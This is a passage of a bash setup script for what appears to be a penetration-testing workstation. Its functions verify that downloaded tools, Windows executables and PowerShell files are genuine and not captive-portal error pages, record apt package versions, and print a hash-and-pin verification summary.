    if head -c 2048 "$f" | grep -qaiE "$pat"; then
        print_success "$desc verified (${sz} bytes)"; PASS=$((PASS+1))
    else
        print_error "$desc is the wrong KIND of file - first bytes do not match /$pat/ (HTML error page?)"
        FAIL=$((FAIL+1))
    fi
    return 0
}

# check_script <path> <desc> - a downloaded shell script that PARSES is a far
# stronger signal than one that merely exists.
check_script() {
    local f=$1 desc=$2
    if [ ! -f "$f" ]; then
        print_error "$desc NOT found"; FAIL=$((FAIL+1)); return 0
    fi
    if bash -n "$f" 2>/dev/null; then
        print_success "$desc verified (parses as shell)"; PASS=$((PASS+1))
    else
        print_error "$desc exists but is NOT valid shell - bad download"; FAIL=$((FAIL+1))
    fi
    return 0
}

# check_repo <dir> <desc> - a clone that exists but is EMPTY (interrupted clone)
# used to pass a plain existence check.
check_repo() {
    local dir=$1 desc=$2 n
    if [ ! -d "$dir" ]; then
        print_error "$desc NOT found"; FAIL=$((FAIL+1)); return 0
    fi
    n=$(find "$dir" -type f 2>/dev/null | wc -l)
    if [ "$n" -lt 2 ]; then
        print_error "$desc is present but nearly empty ($n files) - interrupted clone"
        FAIL=$((FAIL+1))
    else
        print_success "$desc verified ($n files)"; PASS=$((PASS+1))
    fi
    return 0
}

# check_pe <file> <desc> - a Windows payload must be a real PE. Everything in the
# payload set arrives over HTTP, so the failure that matters is a captive portal
# returning an HTML page with a 200 status. A PE starts "MZ".
check_pe() {
    local f=$1 desc=$2
    if [ ! -s "$f" ]; then
        print_error "$desc NOT found"; FAIL=$((FAIL+1)); return 0
    fi
    if head -c 2 "$f" | grep -qa "^MZ"; then
        print_success "$desc verified (valid PE)"; PASS=$((PASS+1))
    else
        print_error "$desc is NOT a PE - captive portal or failed download?"
        FAIL=$((FAIL+1))
    fi
    return 0
}

# check_ps1 <file> <desc> - reject HTML masquerading as a PowerShell script.
check_ps1() {
    local f=$1 desc=$2
    if [ ! -s "$f" ]; then
        print_error "$desc NOT found"; FAIL=$((FAIL+1)); return 0
    fi
    if head -c 512 "$f" | grep -qaiE '<!doctype|<html'; then
        print_error "$desc is HTML, not PowerShell - captive portal?"; FAIL=$((FAIL+1))
    else
        print_success "$desc verified"; PASS=$((PASS+1))
    fi
    return 0
}

# $1 = python module name, $2 = human label
check_pymod() {
    if python3 -c "import $1" &>/dev/null; then
        print_success "$2 verified"; PASS=$((PASS+1))
    else
        print_error "$2 NOT working"; FAIL=$((FAIL+1))
    fi
}

# Print the pin/verification summary. Callers run this next to the APT summary.
# record_apt_versions - put the DISTRO tool versions in pins.lock too.
# pins.lock existed to answer "why does my box behave differently from yours",
# but it only ever held the artifacts we download by hand. The most load-bearing
# tools on the box - impacket, netexec, certipy, bloodhound, neo4j - arrive via
# apt and were completely invisible in a box-to-box diff. Now that apt_install
# upgrades rather than skips, two boxes built a week apart can legitimately carry
# different versions, which makes recording them more important, not less.
record_apt_versions() {
    local pkg ver
    for pkg in "$@"; do
        ver=$(dpkg-query -W -f='${Version}' "$pkg" 2>/dev/null)
        [ -n "$ver" ] && record_pin "apt:$pkg" "$ver" "-" "dpkg"
    done
    return 0
}

pin_summary() {
    echo
    if [ ${#HASH_MISMATCH[@]} -gt 0 ]; then
        print_error "SHA256 MISMATCH on: ${HASH_MISMATCH[*]}"
        print_error "  Treat these as untrusted until explained."
    fi
    if [ ${#UNPINNED[@]} -gt 0 ]; then
        print_warning "${#UNPINNED[@]} artifact(s) fetched without a version pin:"
        print_warning "  ${UNPINNED[*]}"
        print_warning "  Two operators can get different builds. Pin them: bash pins.sh --record"
    fi
    # The all-clear is gated on BOTH lists. It used to check UNPINNED only, so a
    # run with a hash mismatch and nothing unpinned printed the mismatch error and
    # then "Every downloaded artifact was verified" on the very next line - in the
    # summary an operator reads after a 30-minute build, which is exactly where a
    # contradiction gets resolved in favour of the reassuring half.
    if [ ${#UNPINNED[@]} -eq 0 ] && [ ${#HASH_MISMATCH[@]} -eq 0 ]; then
        print_success "Every downloaded artifact was version-pinned and hash-verified."
    fi
    [ -f "$PINS_LOCK" ] && print_status "What this box actually got: $PINS_LOCK"
    print_status "Audit this box against the manifest any time: bash pins.sh --audit"
    return 0
}
